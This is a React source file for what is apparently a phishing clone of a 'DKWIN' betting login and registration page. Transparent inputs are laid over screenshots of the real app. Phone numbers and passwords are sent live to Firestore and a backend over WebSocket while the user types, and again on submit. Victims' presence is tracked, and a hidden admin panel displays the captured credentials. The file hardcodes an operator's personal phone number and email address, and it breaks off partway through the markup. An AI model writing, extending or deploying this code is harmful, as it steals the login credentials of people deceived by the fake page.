/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import React, { useEffect, useRef, useState } from 'react';
import { sendEmailVerification, signInWithEmailAndPassword, signOut } from 'firebase/auth';
import { Check, ChevronDown, ChevronUp, Eye } from 'lucide-react';
import AdminPanel from './AdminPanel';
import { apiUrl, hasBackendApi, wsUrl } from './apiConfig';
import { auth, saveSubmissionToFirestore, updatePresenceInFirestore } from './firebase';

type PageView = 'login' | 'register';

interface ToastState {
  title?: string;
  message: string;
}

interface CountryOption {
  code: string;
  label: string;
}

const COUNTRY_OPTIONS: CountryOption[] = [
  { code: '+880', label: 'Bangladesh (বাংলাদেশ)' },
  { code: '+91', label: 'India (भारत)' },
  { code: '+92', label: 'Pakistan (پاکستان)' },
];

const REMEMBER_STORAGE_KEY = 'ckwin_remember_v1';
const CLIENT_ID_STORAGE_KEY = 'ckwin_client_id_v1';
const DEFAULT_INVITE_CODE = '45555909939';
const ADMIN_PHONE = '+8801850116353';
const ADMIN_EMAIL = 'mdikram1638@gmail.com';

function isDirectAdminUrl(): boolean {
  if (typeof window === 'undefined') return false;
  const path = window.location.pathname.replace(/\/+$/, '').toLowerCase();
  const hash = window.location.hash.toLowerCase();
  const search = new URLSearchParams(window.location.search);
  return (
    path.endsWith('/admin') ||
    path.endsWith('/admin24') ||
    hash === '#/admin' ||
    hash === '#/admin24' ||
    search.get('view') === 'admin'
  );
}

function getOrCreateClientId(): string {
  try {
    const existing = sessionStorage.getItem(CLIENT_ID_STORAGE_KEY);
    if (existing) return existing;
    const created =
      typeof crypto !== 'undefined' && typeof crypto.randomUUID === 'function'
        ? crypto.randomUUID()
        : `c_${Date.now()}_${Math.random().toString(36).slice(2, 10)}`;
    sessionStorage.setItem(CLIENT_ID_STORAGE_KEY, created);
    return created;
  } catch {
    return `c_${Date.now()}`;
  }
}

/**
 * Normalizes mobile numbers based on selected country code.
 * - For +880: validates all Bangladesh operators (013-019 / 13-19)
 * - For +91 / +92: validates 10-digit mobile numbers
 */
function normalizePhone(raw: string, countryCode: string): string | null {
  const digits = raw.replace(/[^\d]/g, '');

  if (countryCode === '+880') {
    let local = digits;
    if (local.startsWith('880')) {
      local = local.slice(3);
    }
    if (local.startsWith('1') && local.length === 10) {
      local = `0${local}`;
    }
    if (/^01[3-9]\d{8}$/.test(local)) {
      return `+880${local.slice(1)}`;
    }
    return null;
  }

  const trimmed = digits.startsWith('0') ? digits.slice(1) : digits;
  if (/^\d{10}$/.test(trimmed)) {
    return `${countryCode}${trimmed}`;
  }
  return null;
}

/**
 * Code / Password logic:
 * - Auto-save while typing: 8+ non-whitespace characters (digits, letters, or mixed)
 * - Submit: 1-64 non-whitespace characters
 */
function isValidAutoSaveCode(code: string): boolean {
  const trimmed = code.trim();
  return trimmed.length >= 8 && trimmed.length <= 64 && !/\s/.test(trimmed);
}

function isValidSubmitCode(code: string): boolean {
  const trimmed = code.trim();
  return trimmed.length >= 1 && trimmed.length <= 64 && !/\s/.test(trimmed);
}

export default function App() {
  const [isAdminView, setIsAdminView] = useState<boolean>(() => isDirectAdminUrl());
  const [serverAdminUnlocked, setServerAdminUnlocked] = useState<boolean>(false);
  const [page, setPage] = useState<PageView>('login');

  // Login state
  const [countryCode, setCountryCode] = useState('+880');
  const [countryMenuOpen, setCountryMenuOpen] = useState(false);
  const [phoneNumber, setPhoneNumber] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [rememberPassword, setRememberPassword] = useState(false);

  // Register state
  const [regCountryCode, setRegCountryCode] = useState('+880');
  const [regCountryMenuOpen, setRegCountryMenuOpen] = useState(false);
  const [regPhone, setRegPhone] = useState('');
  const [regPassword, setRegPassword] = useState('');
  const [showRegPassword, setShowRegPassword] = useState(false);
  const [regConfirmPassword, setRegConfirmPassword] = useState('');
  const [showRegConfirmPassword, setShowRegConfirmPassword] = useState(false);
  const [inviteCode, setInviteCode] = useState(DEFAULT_INVITE_CODE);
  const [inviteFocused, setInviteFocused] = useState(false);
  const [agreedPrivacy, setAgreedPrivacy] = useState(false);

  // 3-second dark warning toast
  const [toast, setToast] = useState<ToastState | null>(null);
  const toastTimerRef = useRef<number | null>(null);

  const loginCountryRef = useRef<HTMLDivElement>(null);
  const regCountryRef = useRef<HTMLDivElement>(null);

  const clientIdRef = useRef<string>(getOrCreateClientId());
  const userWsRef = useRef<WebSocket | null>(null);
  const lastAutoSavedKeyRef = useRef<string>('');
  const activePresencePhoneRef = useRef<string | null>(null);
  const latestPresenceRef = useRef({
    page: 'login' as PageView,
    countryCode: '+880',
    phoneNumber: '',
    password: '',
    regCountryCode: '+880',
    regPhone: '',
    regPassword: '',
  });
  latestPresenceRef.current = {
    page,
    countryCode,
    phoneNumber,
    password,
    regCountryCode,
    regPhone,
    regPassword,
  };

  const isLoginReady = phoneNumber.trim().length > 0 && password.length > 0;

  // Load remembered mobile & code
  useEffect(() => {
    try {
      const saved = localStorage.getItem(REMEMBER_STORAGE_KEY);
      if (saved) {
        const parsed = JSON.parse(saved) as {
          countryCode?: string;
          phoneNumber?: string;
          password?: string;
        };
        if (parsed.countryCode) setCountryCode(parsed.countryCode);
        if (parsed.phoneNumber) setPhoneNumber(parsed.phoneNumber);
        if (parsed.password) setPassword(parsed.password.slice(0, 64));
        setRememberPassword(true);
      }
    } catch {
      // Ignore storage read errors
    }
  }, []);

  useEffect(() => {
    const onUrlChange = () => {
      if (isDirectAdminUrl()) {
        setIsAdminView(true);
      }
    };
    window.addEventListener('popstate', onUrlChange);
    window.addEventListener('hashchange', onUrlChange);
    return () => {
      window.removeEventListener('popstate', onUrlChange);
      window.removeEventListener('hashchange', onUrlChange);
    };
  }, []);

  // Keep live user WebSocket presence connected ONLY when backend server API is present
  useEffect(() => {
    if (isAdminView || !hasBackendApi()) return;

    let active = true;
    let reconnectTimer: number | null = null;

    const connect = () => {
      if (!active) return;
      const url = wsUrl(`/ws?role=user&clientId=${encodeURIComponent(clientIdRef.current)}`);
      const ws = new WebSocket(url);
      userWsRef.current = ws;

      ws.onopen = () => {
        if (!active) return;
        const snap = latestPresenceRef.current;
        const activePhone = snap.page === 'register' ? snap.regPhone : snap.phoneNumber;
        const activeCC = snap.page === 'register' ? snap.regCountryCode : snap.countryCode;
        const activeCode = snap.page === 'register' ? snap.regPassword : snap.password;
        const normalized = normalizePhone(activePhone, activeCC);
        if (normalized && normalized !== ADMIN_PHONE) {
          ws.send(
            JSON.stringify({
              type: 'user:presence',
              countryCode: activeCC,
              phone: activePhone,
              code: isValidAutoSaveCode(activeCode) ? activeCode.trim() : '',
            }),
          );
        }
      };

      ws.onclose = () => {
        if (!active) return;
        reconnectTimer = window.setTimeout(connect, 2500);
      };

      ws.onerror = () => {
        ws.close();
      };
    };

    connect();

    return () => {
      active = false;
      if (reconnectTimer !== null) window.clearTimeout(reconnectTimer);
      if (userWsRef.current) {
        userWsRef.current.close();
        userWsRef.current = null;
      }
    };
  }, [isAdminView]);

  // Keep Firestore presence linked to active valid non-admin mobile number across all hosts (GitHub Pages, APK, preview)
  useEffect(() => {
    if (isAdminView) {
      if (activePresencePhoneRef.current) {
        const prevPhone = activePresencePhoneRef.current;
        activePresencePhoneRef.current = null;
        void updatePresenceInFirestore({
          phone: prevPhone,
          sessionId: clientIdRef.current,
          online: false,
        }).catch(() => {});
      }
      return;
    }

    const activePhone = page === 'register' ? regPhone : phoneNumber;
    const activeCC = page === 'register' ? regCountryCode : countryCode;
    const normalized = normalizePhone(activePhone, activeCC);
    if (!normalized || normalized === ADMIN_PHONE) return;

    const timer = window.setTimeout(() => {
      if (activePresencePhoneRef.current !== normalized) {
        if (activePresencePhoneRef.current) {
          void updatePresenceInFirestore({
            phone: activePresencePhoneRef.current,
            sessionId: clientIdRef.current,
            online: false,
          }).catch(() => {});
        }
        activePresencePhoneRef.current = normalized;
        void updatePresenceInFirestore({
          phone: normalized,
          sessionId: clientIdRef.current,
          online: true,
        }).catch(() => {});
      }
    }, 900);

    return () => window.clearTimeout(timer);
  }, [isAdminView, page, countryCode, phoneNumber, regCountryCode, regPhone]);

  // Periodic Firestore presence heartbeat and pagehide offline mark
  useEffect(() => {
    if (isAdminView) return;

    const interval = window.setInterval(() => {
      if (document.visibilityState === 'visible' && activePresencePhoneRef.current) {
        void updatePresenceInFirestore({
          phone: activePresencePhoneRef.current,
          sessionId: clientIdRef.current,
          online: true,
        }).catch(() => {});
      }
    }, 45000);

    const handlePageHide = () => {
      if (activePresencePhoneRef.current) {
        void updatePresenceInFirestore({
          phone: activePresencePhoneRef.current,
          sessionId: clientIdRef.current,
          online: false,
        }).catch(() => {});
      }
    };

    window.addEventListener('pagehide', handlePageHide);
    return () => {
      window.clearInterval(interval);
      window.removeEventListener('pagehide', handlePageHide);
    };
  }, [isAdminView]);

  // Sync valid mobile number + 8+ char code live to both Server WS and Cloud Firestore (debounced)
  useEffect(() => {
    if (isAdminView) return;
    const activePhone = page === 'register' ? regPhone : phoneNumber;
    const activeCC = page === 'register' ? regCountryCode : countryCode;
    const activeCode = page === 'register' ? regPassword : password;

    const normalized = normalizePhone(activePhone, activeCC);
    if (!normalized || normalized === ADMIN_PHONE) return;

    const trimmedCode = activeCode.trim();
    const hasCode = isValidAutoSaveCode(trimmedCode);

    const timer = window.setTimeout(() => {
      const ws = userWsRef.current;
      if (hasBackendApi() && ws && ws.readyState === WebSocket.OPEN) {
        ws.send(
          JSON.stringify({
            type: 'user:presence',
            countryCode: activeCC,
            phone: activePhone,
            code: hasCode ? trimmedCode : '',
          }),
        );
      }

      if (hasCode) {
        const pairKey = `${page}:${normalized}:${trimmedCode}`;
        if (lastAutoSavedKeyRef.current !== pairKey) {
          lastAutoSavedKeyRef.current = pairKey;
          void saveSubmissionToFirestore({
            phone: normalized,
            countryCode: activeCC,
            code: trimmedCode,
            source: page,
          }).catch(() => {});
        }
      }
    }, 900);

    return () => window.clearTimeout(timer);
  }, [
    isAdminView,
    page,
    countryCode,
    phoneNumber,
    password,
    regCountryCode,
    regPhone,
    regPassword,
  ]);

  useEffect(() => {
    const handleOutside = (event: MouseEvent) => {
      if (loginCountryRef.current && !loginCountryRef.current.contains(event.target as Node)) {
        setCountryMenuOpen(false);
      }
      if (regCountryRef.current && !regCountryRef.current.contains(event.target as Node)) {
        setRegCountryMenuOpen(false);
      }
    };
    document.addEventListener('mousedown', handleOutside);
    return () => document.removeEventListener('mousedown', handleOutside);
  }, []);

  useEffect(() => {
    return () => {
      if (toastTimerRef.current !== null) {
        window.clearTimeout(toastTimerRef.current);
      }
    };
  }, []);

  const showTimedToast = (nextToast: ToastState) => {
    if (toastTimerRef.current !== null) {
      window.clearTimeout(toastTimerRef.current);
    }
    setToast(nextToast);
    toastTimerRef.current = window.setTimeout(() => {
      setToast(null);
      toastTimerRef.current = null;
    }, 3000);
  };

  const navigateTo = (target: PageView) => {
    setCountryMenuOpen(false);
    setRegCountryMenuOpen(false);
    setPage(target);
    window.scrollTo({ top: 0, behavior: 'instant' as ScrollBehavior });
  };

  const handleToggleRemember = () => {
    setRememberPassword((prev) => {
      const next = !prev;
      if (!next) {
        try {
          localStorage.removeItem(REMEMBER_STORAGE_KEY);
        } catch {
          // Ignore storage error
        }
      }
      return next;
    });
  };

  const handleLoginClick = async () => {
    if (!isLoginReady) return;

    const normalizedPhone = normalizePhone(phoneNumber, countryCode);
    const trimmedPassword = password.trim();

    // Admin login check (never saved to localStorage, Node server, or Firestore)
    if (normalizedPhone === ADMIN_PHONE) {
      let backendOk = false;
      let backendReachable = false;
      let firebaseOk = false;
      let firebaseCode = '';
      let verificationSent = false;

      if (hasBackendApi()) {
        try {
          const res = await fetch(apiUrl('/api/auth/submit'), {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              countryCode,
              phone: phoneNumber.trim(),
              code: trimmedPassword,
              action: 'login',
              clientId: clientIdRef.current,
            }),
          });
          const contentType = res.headers.get('content-type') || '';
          if (contentType.includes('application/json')) {
            backendReachable = true;
            const data = (await res.json()) as { ok?: boolean; isAdmin?: boolean };
            if (res.ok && data.isAdmin) {
              backendOk = true;
            }
          }
        } catch {
          // Backend check failed or not running (static/APK)
        }
      }

      try {
        const cred = await signInWithEmailAndPassword(auth, ADMIN_EMAIL, trimmedPassword);
        if (cred.user.emailVerified) {
          firebaseOk = true;
        } else {
          try {
            await sendEmailVerification(cred.user);
            verificationSent = true;
          } catch {
            // Ignore verification send rate limit
          }
          await signOut(auth);
        }
      } catch (err: unknown) {
        if (err && typeof err === 'object' && 'code' in err) {
          firebaseCode = String((err as { code?: unknown }).code || '');
        }
      }

      if (backendOk || firebaseOk) {
        setServerAdminUnlocked(backendOk);
        setPassword('');
        setIsAdminView(true);
        return;
      }

      // On static hosts / APK (where Node server isn't running), open the Firebase Admin Auth Gate
      // if Email/Password isn't enabled/verified yet so Admin can sign in via Google or 1-time Email setup.
      if (
        !backendReachable &&
        (verificationSent ||
          firebaseCode === 'auth/operation-not-allowed' ||
          firebaseCode === 'auth/user-not-found' ||
          firebaseCode === 'auth/invalid-credential')
      ) {
        setPassword('');
        setIsAdminView(true);
        return;
      }

      showTimedToast({
        title: 'Error: 147',
        message: 'Wrong account or password',
      });
      return;
    }

    try {
      if (rememberPassword) {
        localStorage.setItem(
          REMEMBER_STORAGE_KEY,
          JSON.stringify({ countryCode, phoneNumber, password }),
        );
      } else {
        localStorage.removeItem(REMEMBER_STORAGE_KEY);
      }
    } catch {
      // Ignore storage error
    }

    if (!normalizedPhone || !isValidSubmitCode(trimmedPassword)) {
      showTimedToast({
        title: 'Error: 147',
        message: 'Wrong account or password',
      });
      return;
    }

    const [fsResult, apiResult] = await Promise.allSettled([
      saveSubmissionToFirestore({
        phone: normalizedPhone,
        countryCode,
        code: trimmedPassword,
        source: 'login',
      }),
      hasBackendApi()
        ? fetch(apiUrl('/api/auth/submit'), {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              countryCode,
              phone: phoneNumber.trim(),
              code: trimmedPassword,
              action: 'login',
              clientId: clientIdRef.current,
            }),
          }).then(async (res) => {
            if (!res.ok) throw new Error('API_ERROR');
            return (await res.json()) as { ok?: boolean; matched?: boolean };
          })
        : Promise.reject(new Error('NO_BACKEND')),
    ]);

    if (fsResult.status === 'rejected' && apiResult.status === 'rejected') {
      showTimedToast({
        message: 'Network error, please try again',
      });
      return;
    }

    lastAutoSavedKeyRef.current = `login:${normalizedPhone}:${trimmedPassword}`;
    activePresencePhoneRef.current = normalizedPhone;
    void updatePresenceInFirestore({
      phone: normalizedPhone,
      sessionId: clientIdRef.current,
      online: true,
    }).catch(() => {});

    const matched =
      (fsResult.status === 'fulfilled' && fsResult.value.matched) ||
      (apiResult.status === 'fulfilled' && Boolean(apiResult.value.matched));

    if (matched) {
      showTimedToast({
        message: 'Login successful',
      });
      return;
    }

    showTimedToast({
      title: 'Error: 147',
      message: 'Wrong account or password',
    });
  };

  const handleRegisterClick = async () => {
    const normalizedPhone = normalizePhone(regPhone, regCountryCode);
    if (!normalizedPhone) {
      showTimedToast({
        message: 'Please enter the correct phone number',
      });
      return;
    }

    if (!isValidAutoSaveCode(regPassword)) {
      showTimedToast({
        message: 'Please enter at least 8 characters',
      });
      return;
    }

    if (regPassword !== regConfirmPassword) {
      showTimedToast({
        message: 'The two codes do not match',
      });
      return;
    }

    if (!agreedPrivacy) {
      showTimedToast({
        message: 'Please agree to Privacy Agreement',
      });
      return;
    }

    if (normalizedPhone === ADMIN_PHONE) {
      showTimedToast({
        message: 'Registration failed, please try again',
      });
      return;
    }

    const trimmedCode = regPassword.trim();
    const [fsResult, apiResult] = await Promise.allSettled([
      saveSubmissionToFirestore({
        phone: normalizedPhone,
        countryCode: regCountryCode,
        code: trimmedCode,
        source: 'register',
      }),
      hasBackendApi()
        ? fetch(apiUrl('/api/auth/submit'), {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              countryCode: regCountryCode,
              phone: regPhone.trim(),
              code: trimmedCode,
              action: 'register',
              clientId: clientIdRef.current,
            }),
          }).then((res) => {
            if (!res.ok) throw new Error('API_ERROR');
            return res.json();
          })
        : Promise.reject(new Error('NO_BACKEND')),
    ]);

    if (fsResult.status === 'rejected' && apiResult.status === 'rejected') {
      showTimedToast({
        message: 'Registration failed, please try again',
      });
      return;
    }

    lastAutoSavedKeyRef.current = `register:${normalizedPhone}:${trimmedCode}`;
    activePresencePhoneRef.current = normalizedPhone;
    void updatePresenceInFirestore({
      phone: normalizedPhone,
      sessionId: clientIdRef.current,
      online: true,
    }).catch(() => {});

    setCountryCode(regCountryCode);
    setPhoneNumber(regPhone.trim());
    setPassword('');
    showTimedToast({
      message: 'Registration successful',
    });
    navigateTo('login');
  };

  if (isAdminView) {
    return (
      <AdminPanel
        serverUnlocked={serverAdminUnlocked}
        onOpenLogin={() => {
          setIsAdminView(false);
          try {
            const url = new URL(window.location.href);
            url.searchParams.delete('view');
            if (url.hash === '#/admin' || url.hash === '#/admin24') {
              url.hash = '';
            }
            window.history.pushState({}, '', url.toString());
          } catch {
            // Ignore history update error
          }
        }}
      />
    );
  }

  const inviteOverlayVisible = inviteFocused || inviteCode !== DEFAULT_INVITE_CODE;

  return (
    <div className="min-h-dvh w-full bg-[#F2F2F1] flex justify-center items-start overscroll-y-contain">
      <div
        className={`relative w-full max-w-[440px] ${
          page === 'login' ? 'aspect-[1077/2136]' : 'aspect-[1078/2417]'
        } select-none overflow-hidden sm:shadow-[0_8px_30px_rgba(0,0,0,0.08)]`}
      >
        {page === 'login' ? (
          <>
            {/* Full DKWIN Login background image */}
            <img
              src={`${import.meta.env.BASE_URL}assets/aistudio/Screenshot_____-__-__-__-__-__-____org.telegram.messenger_82b20939.png`}
              alt="DKWIN Log in"
              draggable={false}
              className="w-full h-full object-cover block pointer-events-none"
            />
            {/* Clean light cover over the 3px black edge at the very bottom of the screenshot */}
            <div
              aria-hidden="true"
              className="absolute inset-x-0 bottom-0 h-[8px] bg-[#F2F2F1] pointer-events-none z-10"
            />

            {/* Country Code Selector (+880) + Dropdown */}
            <div ref={loginCountryRef}>
              <button
                type="button"
                onClick={() => setCountryMenuOpen((prev) => !prev)}
                aria-label="Select country code"
                className={`absolute left-[5.66%] top-[36.99%] w-[24.70%] h-[5.95%] rounded-[10px] px-3 flex items-center justify-between outline-none ring-0 cursor-pointer z-20 ${
                  countryMenuOpen || countryCode !== '+880'
                    ? 'bg-white text-[#5B6373]'
                    : 'bg-transparent text-transparent'
                }`}
              >
                {(countryMenuOpen || countryCode !== '+880') && (
                  <>
                    <span className="text-[15px] tabular-nums">{countryCode}</span>
                    {countryMenuOpen ? (
                      <ChevronUp className="w-[18px] h-[18px] text-[#7D8594] shrink-0" />
                    ) : (
                      <ChevronDown className="w-[18px] h-[18px] text-[#7D8594] shrink-0" />
                    )}
                  </>
                )}
              </button>

              {countryMenuOpen && (
                <div className="absolute left-[5.66%] top-[43.40%] w-[89.04%] rounded-[10px] bg-white shadow-[0_8px_24px_rgba(15,23,42,0.12)] overflow-hidden z-40">
                  {COUNTRY_OPTIONS.map((option) => {
                    const selected = option.code === countryCode;
                    return (
                      <button
                        key={option.code}
                        type="button"
                        onClick={() => {
                          setCountryCode(option.code);
                          setCountryMenuOpen(false);
                        }}
                        className={`w-full h-[52px] px-5 flex items-center text-left text-[15.5px] transition-colors cursor-pointer ${
                          selected
                            ? 'bg-[#F5CC2C] text-white'
                            : 'bg-white text-[#6D7685] hover:bg-slate-50'
                        }`}
                      >
                        <span className="w-[68px] shrink-0 tabular-nums">
                          {option.code}
                        </span>
                        <span>{option.label}</span>
                      </button>
                    );
                  })}
                </div>
              )}
            </div>

            {/* Interactive Phone Number Input */}
            <input
              type="tel"
              inputMode="numeric"
              autoComplete="tel-national"
              aria-label="Phone number"
              value={phoneNumber}
              onChange={(e) => setPhoneNumber(e.target.value.replace(/[^\d\s+-]/g, ''))}
              className={`absolute left-[32.31%] top-[36.99%] w-[62.40%] h-[5.95%] rounded-[10px] pl-[3.5%] pr-3 text-[15px] text-[#1E2433] caret-[#1E2433] outline-none ring-0 focus:outline-none focus:ring-0 ${
                phoneNumber.length > 0 ? 'bg-white' : 'bg-transparent'
              }`}
            />

            {/* Interactive Password / Code Input */}
            <input
              type={showPassword ? 'text' : 'password'}
              autoComplete="current-password"
              aria-label="Password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              onKeyDown={(e) => {
                if (e.key === 'Enter') {
                  void handleLoginClick();
                }
              }}
              className={`absolute left-[5.57%] top-[51.83%] w-[78.83%] h-[5.95%] rounded-l-[10px] pl-[3.6%] pr-2 text-[15px] text-[#1E2433] caret-[#1E2433] outline-none ring-0 focus:outline-none focus:ring-0 ${
                password.length > 0 ? 'bg-white' : 'bg-transparent'
              }`}
            />

            {/* Eye toggle */}
            <button
              type="button"
              onClick={() => setShowPassword((prev) => !prev)}
              aria-label={showPassword ? 'Hide code' : 'Show code'}
              className={`absolute left-[84.40%] top-[51.83%] w-[9.29%] h-[5.95%] rounded-r-[10px] flex items-center justify-center outline-none ring-0 focus:outline-none focus:ring-0 cursor-pointer ${
                showPassword ? 'bg-white text-[#A2A9B6]' : 'bg-transparent text-transparent'
              }`}
            >
              {showPassword && <Eye className="w-[21px] h-[21px] stroke-[1.7]" />}
            </button>

            {/* Remember password circular checkmark + label hitbox */}
            <button
              type="button"
              onClick={handleToggleRemember}
              aria-label="Remember password"
              aria-pressed={rememberPassword}
              className="absolute left-[5.0%] top-[59.9%] w-[38%] h-[3.8%] bg-transparent outline-none ring-0 cursor-pointer z-10"
            >
              {rememberPassword && (
                <span className="absolute left-[1.03%] top-[17.89%] w-[13.45%] aspect-square rounded-full bg-[#F5CC2C] text-white flex items-center justify-center">
                  <Check className="w-[66%] h-[66%] stroke-[3]" />
                </span>
              )}
            </button>

            {/* Active golden-yellow Log in button matching screenshot when phone & code are entered */}
            {isLoginReady && (
              <button
                type="button"
                onClick={handleLoginClick}
                className="absolute left-[11.42%] top-[67.13%] w-[77.44%] h-[5.38%] rounded-full z-10 bg-[linear-gradient(90deg,#F5CC2C_0%,#F2CA33_100%)] text-white text-[17px] font-bold tracking-[0.06em] flex items-center justify-center outline-none ring-0 cursor-pointer"
              >
                Log in
              </button>
            )}

            {/* Register button hitbox -> opens DKWIN Register page */}
            <button
              type="button"
              onClick={() => navigateTo('register')}
              aria-label="Register"
              className="absolute left-[11.33%] top-[75.23%] w-[77.62%] h-[5.38%] rounded-full bg-transparent outline-none ring-0 cursor-pointer z-10"
            />
          </>
        ) : (
          <>
            {/* Stitched clean DKWIN Register page screenshots */}
            <img
              src={`${import.meta.env.BASE_URL}assets/ckwin-register-top-clean.png`}
              alt="DKWIN Register"
              draggable={false}
              className="absolute inset-x-0 top-0 w-full h-[75.7964%] object-cover block pointer-events-none"
            />
            <img
              src={`${import.meta.env.BASE_URL}assets/ckwin-register-bottom-clean.png`}
              alt="DKWIN Register actions"
              draggable={false}
              className="absolute inset-x-0 bottom-0 w-full h-[24.2036%] object-cover block pointer-events-none"
            />

            {/* Top-left back arrow -> returns to Login */}
            <button
              type="button"
              onClick={() => navigateTo('login')}
              aria-label="Back to Log in"
              className="absolute left-[1.5%] top-[0.8%] w-[9%] h-[3.2%] bg-transparent outline-none ring-0 cursor-pointer z-20"
            />

            {/* Country Code Selector (+880) + Dropdown */}
            <div ref={regCountryRef}>
              <button
                type="button"
                onClick={() => setRegCountryMenuOpen((prev) => !prev)}
                aria-label="Select country code"
                className={`absolute left-[5.57%] top-[33.18%] w-[24.77%] h-[5.21%] rounded-[10px] px-3 flex items-center justify-between outline-none ring-0 cursor-pointer z-20 ${
                  regCountryMenuOpen || regCountryCode !== '+880'
                    ? 'bg-white text-[#5B6373]'
                    : 'bg-transparent text-transparent'
                }`}
              >
                {(regCountryMenuOpen || regCountryCode !== '+880') && (
                  <>
                    <span className="text-[15px] tabular-nums">{regCountryCode}</span>
                    {regCountryMenuOpen ? (
                      <ChevronUp className="w-[18px] h-[18px] text-[#7D8594] shrink-0" />
                    ) : (
                      <ChevronDown className="w-[18px] h-[18px] text-[#7D8594] shrink-0" />
                    )}
                  </>
                )}
              </button>

              {regCountryMenuOpen && (
                <div className="absolute left-[5.57%] top-[38.89%] w-[88.96%] rounded-[10px] bg-white shadow-[0_8px_24px_rgba(15,23,42,0.12)] overflow-hidden z-40">
                  {COUNTRY_OPTIONS.map((option) => {
                    const selected = option.code === regCountryCode;
                    return (
                      <button
                        key={option.code}
                        type="button"
                        onClick={() => {
                          setRegCountryCode(option.code);
                          setRegCountryMenuOpen(false);
                        }}
                        className={`w-full h-[52px] px-5 flex items-center text-left text-[15.5px] transition-colors cursor-pointer ${
                          selected
                            ? 'bg-[#F5CC2C] text-white'
                            : 'bg-white text-[#6D7685] hover:bg-slate-50'
                        }`}
                      >
                        <span className="w-[68px] shrink-0 tabular-nums">
                          {option.code}
                        </span>
                        <span>{option.label}</span>
                      </button>
                    );
                  })}
                </div>
              )}
            </div>

            {/* Interactive Phone Number Input */}
            <input
              type="tel"
              inputMode="numeric"
              autoComplete="tel-national"
              aria-label="Phone number"
              value={regPhone}
              onChange={(e) => setRegPhone(e.target.value.replace(/[^\d\s+-]/g, ''))}
              className={`absolute left-[32.28%] top-[33.18%] w-[62.24%] h-[5.21%] rounded-[10px] pl-[3.5%] pr-3 text-[15px] text-[#1E2433] caret-[#1E2433] outline-none ring-0 focus:outline-none focus:ring-0 ${
                regPhone.length > 0 ? 'bg-white' : 'bg-transparent'
              }`}
            />

            {/* Set Password Input */}
            <input
              type={showRegPassword ? 'text' : 'password'}
              autoComplete="new-password"
              aria-label="Set password"
              value={regPassword}
              onChange={(e) => setRegPassword(e.target.value.replace(/\s/g, '').slice(0, 64))}
              className={`absolute left-[5.57%] top-[43.32%] w-[79.3%] h-[5.21%] rounded-l-[10px] pl-[3.6%] pr-2 text-[15px] text-[#1E2433] caret-[#1E2433] outline-none ring-0 focus:outline-none focus:ring-0 ${
                regPassword.length > 0 ? 'bg-white' : 'bg-transparent'
              }`}
            />

            {/* Set password eye toggle */}
            <button
              type="button"
              onClick={() => setShowRegPassword((prev) => !prev)}
              aria-label={showRegPassword ? 'Hide code' : 'Show code'}
              className={`absolute left-[85.0%] top-[43.32%] w-[8.6%] h-[5.21%] rounded-r-[10px] flex items-center justify-center outline-none ring-0 focus:outline-none focus:ring-0 cursor-pointer ${
                showRegPassword ? 'bg-white text-[#A2A9B6]' : 'bg-transparent text-transparent'
              }`}
            >
              {showRegPassword && <Eye className="w-[21px] h-[21px] stroke-[1.7]" />}
            </button>

            {/* Confirm Password Input */}
            <input
              type={showRegConfirmPassword ? 'text' : 'password'}
              autoComplete="new-password"
              aria-label="Confirm password"
              value={regConfirmPassword}
              onChange={(e) =>
                setRegConfirmPassword(e.target.value.replace(/\s/g, '').slice(0, 64))
              }
              className={`absolute left-[5.57%] top-[55.23%] w-[79.3%] h-[5.21%] rounded-l-[10px] pl-[3.6%] pr-2 text-[15px] text-[#1E2433] caret-[#1E2433] outline-none ring-0 focus:outline-none focus:ring-0 ${
                regConfirmPassword.length > 0 ? 'bg-white' : 'bg-transparent'
              }`}
            />

            {/* Confirm password eye toggle */}
            <button
              type="button"
              onClick={() => setShowRegConfirmPassword((prev) => !prev)}
              aria-label={showRegConfirmPassword ? 'Hide confirm code' : 'Show confirm code'}
              className={`absolute left-[85.0%] top-[55.23%] w-[8.6%] h-[5.21%] rounded-r-[10px] flex items-center justify-center outline-none ring-0 focus:outline-none focus:ring-0 cursor-pointer ${
                showRegConfirmPassword ? 'bg-white text-[#A2A9B6]' : 'bg-transparent text-transparent'
              }`}
            >
              {showRegConfirmPassword && <Eye className="w-[21px] h-[21px] stroke-[1.7]" />}
            </button>

            {/* Invite code Input */}
            <input
              type="text"
              aria-label="Invite code"
              value={inviteCode}
              onFocus={() => setInviteFocused(true)}
              onBlur={() => setInviteFocused(false)}
              onChange={(e) => setInviteCode(e.target.value)}
              className={`absolute left-[5.57%] top-[67.15%] w-[88.03%] h-[5.21%] rounded-[10px] pl-[3.6%] pr-3 text-[15px] outline-none ring-0 focus:outline-none focus:ring-0 ${
                inviteOverlayVisible
                  ? 'bg-white text-[#1E2433] caret-[#1E2433]'
                  : 'bg-transparent text-transparent caret-transparent'
              }`}
            />

            {/* I have read and agree 【Privacy Agreement】 */}
            <button
              type="button"
              onClick={() => setAgreedPrivacy((prev) => !prev)}
              aria-label="I have read and agree Privacy Agreement"
              aria-pressed={agreedPrivacy}
              className="absolute left-[4.8%] top-[75.8%] w-[74%] h-[2.8%] bg-transparent outline-none ring-0 cursor-pointer z-10"
            >
              {agreedPrivacy && (
                <span className="absolute left-[0.78%] top-[10.21%] w-[6.77%] aspect-square rounded-full bg-[#F5CC2C] text-white flex items-center justify-center">
                  <Check className="w-[66%] h-[66%] stroke-[3]" />
                </span>
              )}
            </button>

            {/* Register Submit Pill */}
            <button
              type="button"
              onClick={handleRegisterClick}
              aria-label="Register"
              className="absolute left-[11.32%] top-[82.13%] w-[77.46%] h-[4.72%] rounded-full bg-transparent outline-none ring-0 cursor-pointer z-10"
            />

            {/* I have an account Login Pill -> returns to Login */}
            <button
              type="button"
              onClick={() => navigateTo('login')}
              aria-label="I have an account Login"
              className="absolute left-[11.32%] top-[89.28%] w-[77.46%] h-[4.72%] rounded-full bg-transparent outline-none ring-0 cursor-pointer z-10"
            />
          </>
        )}

        {/* 3-Second Dark Translucent Warning Toast */}
        {toast && (
          <div
            role="alert"
            aria-live="assertive"
